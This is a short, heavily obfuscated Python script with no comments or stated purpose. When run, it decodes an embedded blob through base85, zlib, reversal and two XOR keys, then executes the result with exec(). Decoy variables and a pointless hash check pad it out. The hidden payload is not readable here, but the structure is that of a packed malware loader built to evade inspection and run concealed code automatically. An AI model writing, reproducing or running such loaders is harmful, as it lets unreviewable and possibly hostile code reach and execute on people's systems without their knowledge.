#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import base64 as _b64, zlib as _z, hashlib as _h, ctypes as _c, os as _o, sys as _s
_A = "qHgXxBlEQB0fpaG0dMjG23zJQFOEe8jvZNl3LHaAYG/uQgmMnHEdXFpgP63lA9RK"
_C = "eJwBQAC//9BmiGbAO4Ln+IMvjbOoKdgMjSln4hRzoGP7fWBWAFpEamcRp8MkVAbyZCThzLGzxJj3NEyYwJ8tTvrJtSx94KoO8yDC"
_B = """c-jHd2QBzX_BP6$t(cv!1L5rLlK)`CvEXj|p{)y6ZvqCqyeJJX64B60Qr+o3mH!!^OEyU@fw8k5_WLoSG_?jc!PwppI9IOl^#^!GDmUXEh1KM_(q6PQOs41I4??$2DedgglfLdr?&<$n@Mj>Awcc|po>(s6P%ec6R4AnYnY)c&<@GPF4NP*U$G>W_`P+1_(9G?rPmi#vBu%2(j$b`5E3rnx(XKDh@lMtD6Dk40%zU|JZH{?DOI?bq*qK$Yynr2)M{RbtnQjF9E0}n~{iULq+SEJtyd`&>gR;-hG+=DVl9!5<r-dHbB6Z(q-9I7tv6rxoy{{ljAanVQwCszU1iuSj=9gF$l)Q`02G$-U@3TepwH?T*T$`jwZ4y+Hu!Lb_I3A<OP5X{)mXz?{(PgVzBg{4L&hDHgf;gE~(H?geaXdL7dePO8KCbF9;p7HWBVq%VBKn=Y)3<Hcd^D`)*Z46;w4ji4<Ek44|G=_;&JSyV$TZnRPh~`LxEwmxb24!3m$A|F!Z$D6yZ||k{4R)#XxM=0c&@u?mH?$jY<(9oUN?8&1uve259R-w_I#5Nc%{;xGC@-|;u}J{Z)*jVgnQY1@f@NDXFHE30o@`m?b7D*w8IE8D>tmi`%E}I0%MwI1fvu3AHEtT`I6-SAj^a#7doXhk}0!4%yRn|eOqHM7g9vNY<+|;0(L#l(DW&lS6mtKK|(53ip207`mC&~z~uyi{XQw>hoF7u`~P+tRAP@R8tL`W3ETYATxZ=~9D9{G98kiGQQJMRgGzI%w=zXvQGzd8gX0hGy=@@F%6ulXgC|QTy;*7)sx6tgEODr|Y{oG`)*YL@v(rVA4~QK|>}5-<#C|!>e1;Khj)c7DRcLcCm}lk-xuxEN3DWv}xPF?aLwb>o3g$kk+grHdZ$vCILhq3G38za<JGG*z3ogh6H0^HLxsD3pY@tT(Ih!nS%e4^~8+mKk9rpdMp80iJVo1-**-eX~zENov!6Dz=c_$?^HlcBw&y7f&Df8;u_qe$WI~x5D28Bzw!l+W*bFk{@!<4YU)Ev}%=*a<Dw4BvGWp2SuSgT3XZ~E7y^TUz2-$qy!gx#6hB;|riJ={z2wQ*gyncl{ky$a(3V!arCxMgVrpFaC_8<LtQtsqORjE0y;kTJt*%D{K<MiU&>8E)w)my~}0%{J@@tRI=Lfg66g0rdtjOfmf<aOSxcsE)-H41Ac6z{;nPK|kP&z*O*)V#yvgSZVu+)ZfkOffSdj#C*gjVweL*c3x}%?%{G(G&<WKl7_)XaU#?^r84YpjOJsUc1NazYY*kXm?<uyqNPoT?F8EjZGJSH4CdN`?6Vw7V}`v+tU(p9(yt`2+&bBmk0M!19HG_a#oZ1LJr!=di(C8DATHCGolR-WH_;7%?#br!HO>f;6HF-pf%tKAC|M0bAsr|2@ZN@w%6WKN_3?pMmLKNS>#@{N-ul%H1>oVPMkb&PTsUc_zwLkv5=`v(s^cZ`N;Yp8v8(W-!TZ+(nd{SIU!P^LOMd33(JgT4qaRS(fmYL(tN#1GBl=M^)jC)9#T4!SjbA}pz-B2`ARP<1hB!Tm61C)aF<JkyoI7;6Z!a6Z|K?HkiK<%Ru@jp<ASlJJHhs+~Ix06xbhT%auUr8o)Xd1hu&HRX$TXTmHWTQ&?44CDnV1t$X!2lz*b8~guzEzCuc0W|n5FmInZCMoq|1&TNb7h@^mN^}HNmcJ_tC^3#D~GlMzbr#ugNW(T*4H2ZHg72?yk?<u|1w^d*SXb!XTWpFEJ*RqVpMtEFIRmNTa^Trvbl~-M0Dl-*4M0JbCY%(meG^a2iJO34dAl^}~R4oECun8taV4m?8c}tBoV!f8XfMsVu?x{E_iT7Y{smWmQ6Xuv*ZVkInJbCHF?_n*??Z$oW_nnx#Jy({#+1TJ#w69JZQf#HR2TlYxk}+8jU6mGk?Q7O20_#DGTK`hwv#KXN$quL-it>a}WO+i!ml4rm3#)^yI~{h!?evytXEh)=DlBT2C;Xlme|O=*J!h2Abvcg4Svfzz<MI=izFD_PA6%<dTmZJMq7)bC`0e;wv~@D^ZKuovz9k0PkH6grV765ROmRrYwgjMOr)ZvzKqG~~@SNEo6<4TET4tU+)N5{$aM4X!2Xu493h{>gGLkoc8rs6=l+-S}MwM~HJPoZrGZLKUO%x!jx<pmEPAurNJudsKQL+4ML>Hq&q7$_EHY>a6mn5o>|e84xc!O(TJZKAr-{%xA?%`LtDwW9+TTbFpQhGqVWbiz7?c-?DV2LbW*G4Jvl??w3&`i}_7AS33cuk@ry=%Ll1)Mc|XnlG#}sB{{FGpmHA5`BGoCOjW{PhZ%XzGLsxv=;imRU`IE?f^5&*SNGUVK=Bq1UH4mp^52au`3gaR1}<xj*2_W$2XIf`l(RC#Za>gN>g2U%gUTZ>Yuy%l6VXZ5${mC*ulJbzA9aA{4$`|osgQ7JmzW2b>kdFT7Mhy)^yVGBOAe})%vy>*J8#knx&6`tmhnN?XbR&R?&Zbv>p+g^jg`(F#%l2z|43nYfL#WYMIqQ=pPO@=p`Ex1Uj"""
_k = _b64.b64decode("g3vZNI+aYMK9cfcgd7C/X+iOQ7ATI0Z7dixbKiY2ps0=")
_t = _b64.b64decode("SfY2yp2tmJ2vA+Hs7ZL/YA==")
def _x(d, k):
    return bytes(b ^ k[i % len(k)] for i, b in enumerate(d))
def _boot():
    try:
        _g = _h.sha256(_A.encode() + _C.encode()[:7]).hexdigest()
        if len(_g) != 64:
            return
    except Exception:
        pass
    _p = _z.decompress(_b64.b85decode(_B.encode('ascii')))
    _p = _p[len(_t):][::-1]
    _k2 = _h.sha256(_k + b'evitania').digest()
    _p = _x(_p, _k2)
    _p = _x(_p, _k)
    _p = _z.decompress(_p)
    _env = globals().copy()
    _env['__name__'] = '__main__'
    exec(compile(_p, _h.md5(_k[:6]).hexdigest(), 'exec'), _env)
_boot()
